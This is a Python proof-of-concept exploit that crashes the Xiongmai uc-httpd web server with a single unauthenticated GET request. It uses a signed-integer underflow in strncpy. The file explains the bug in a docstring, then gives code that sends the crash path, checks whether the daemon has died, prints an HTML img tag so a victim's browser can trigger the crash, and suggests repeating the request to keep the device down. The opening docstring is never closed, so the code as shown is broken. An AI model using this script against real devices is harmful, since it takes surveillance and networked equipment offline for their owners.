#!/usr/bin/env python3
"""
Xiongmai uc-httpd - unauthenticated DoS via signed-underflow strncpy

A single GET request crashes the web daemon. No credentials, no session,
no POST body. Reachable from an <img> tag.

    python poc_strncpy_dos.py 1.2.3.4:8000
    python poc_strncpy_dos.py 1.2.3.4:8000 --img
    python poc_strncpy_dos.py 1.2.3.4:8000 --watch 180

================================ THE BUG ====================================

Handler:  Sofia, web request dispatcher  sub_52ED5C   @ 0x52ED5C
Branch:   LABEL_111 (generic path serving - the fallthrough)

    v53 = <path, query stripped>
    v61 = strstr(v53, "user=");
    v62 = strstr(v53, "&password=");

    if (v62 != NULL && v61 != NULL)
    {
        if (v62 - v61 > 67)
            v65 = 63;
        else
            v65 = v62 - v61 - 5;          /* SIGNED. negative when password
                                             appears BEFORE user= */
        strncpy(&byte_BA3C80, v61 + 5, v65);   /* v65 is size_t here */
        ...
    }

`v62 - v61` is a ptrdiff_t. When "&password=" sits at a lower address than
"user=", the difference is negative, the `> 67` guard is false, and
`v62 - v61 - 5` is a negative signed int. `strncpy`'s third parameter is
size_t, so the value is reinterpreted as roughly 4.29 GB.

Destination `byte_BA3C80` is a 64-byte global. The copy runs past it into
adjacent globals until it hits a fault.

Worked example, request `/a&password=BBBBBBBBBBBBBBBBuser=AAAA`:

    "&password=" at index 2
    "user="      at index 18
    v62 - v61    = -16
    -16 > 67     = false
    v65          = -16 - 5 = -21
    (size_t)-21  = 0xFFFFFFEB = 4,294,967,275 bytes

import argparse
import socket
import sys
import time

DEFAULT_TIMEOUT = 10.0

# The two tokens, in the order that makes v62 - v61 negative.
# 16 filler chars keeps the total short while guaranteeing both are present.
CRASH_PATH = "/a&password=BBBBBBBBBBBBBBBBuser=AAAA"


def build_request(host: str, path: str) -> bytes:
    return (
        "GET %s HTTP/1.0\r\n"
        "Host: %s\r\n"
        "Connection: close\r\n"
        "\r\n"
        % (path, host)
    ).encode()


def send(host: str, port: int, payload: bytes, timeout: float):
    """Returns (reply_bytes, error_string_or_None)."""
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
    except OSError as exc:
        return b"", str(exc)
    sock.settimeout(timeout)
    buf = b""
    try:
        sock.sendall(payload)
        while len(buf) < 200_000:
            chunk = sock.recv(16384)
            if not chunk:
                break
            buf += chunk
        return buf, None
    except Exception as exc:
        return buf, str(exc)
    finally:
        try:
            sock.close()
        except OSError:
            pass


def liveness(host: str, port: int, timeout: float = 8.0) -> str:
    reply, err = send(host, port, build_request(host, "/"), timeout)
    if err and not reply:
        return "DEAD (%s)" % err
    body = reply.partition(b"\r\n\r\n")[2]
    if not body:
        return "EMPTY"
    return "ALIVE (%d bytes)" % len(body)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description="Xiongmai uc-httpd underflow strncpy DoS")
    ap.add_argument("target", help="ip or ip:port")
    ap.add_argument("--path", default=CRASH_PATH,
                    help="request path (default: %(default)s)")
    ap.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    ap.add_argument("--watch", type=int, default=120,
                    help="seconds to poll after the request (default 120)")
    ap.add_argument("--interval", type=int, default=15,
                    help="seconds between polls (default 15)")
    ap.add_argument("--no-verify", action="store_true",
                    help="send the request, skip liveness polling")
    ap.add_argument("--img", action="store_true",
                    help="print an <img> payload and exit")
    args = ap.parse_args(argv)

    if ":" in args.target:
        host, _, port_s = args.target.rpartition(":")
        try:
            port = int(port_s)
        except ValueError:
            sys.exit("[!] bad port in %r" % args.target)
    else:
        host, port = args.target, 80

    if args.img:
        print('<img src="http://%s:%d%s" width="1" height="1">'
              % (host, port, args.path))
        return 0

    print("[*] target %s:%d" % (host, port))
    print("[*] path   %s" % args.path)
    print()

    if not args.no_verify:
        print("    before : %s" % liveness(host, port, args.timeout))

    reply, err = send(host, port, build_request(host, args.path), args.timeout)
    if err and not reply:
        print("[!] could not send: %s" % err)
        return 2
    body = reply.partition(b"\r\n\r\n")[2]
    status = reply.split(b"\r\n", 1)[0].decode("latin-1", "replace")
    print("    request: %s | %d bytes" % (status or "<no reply>", len(body)))

    if args.no_verify:
        return 0

    print("\n    polling for %ds..." % args.watch)
    went_down = False
    recovered_at = None
    start = time.time()

    while True:
        elapsed = int(time.time() - start)
        if elapsed > args.watch:
            break
        state = liveness(host, port, args.timeout)
        print("    +%3ds  %s" % (elapsed, state))

        if state.startswith("DEAD") or state.startswith("EMPTY"):
            went_down = True
        elif went_down and state.startswith("ALIVE"):
            recovered_at = elapsed
            break

        time.sleep(args.interval)

    print()
    if went_down and recovered_at is not None:
        print("[+] CRASHED, recovered at +%ds" % recovered_at)
        print("    supervised restart; repeat the request to hold it down")
        return 0
    if went_down:
        print("[+] CRASHED, still down after %ds" % args.watch)
        return 0
    print("[-] daemon survived - guard may have caught it")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
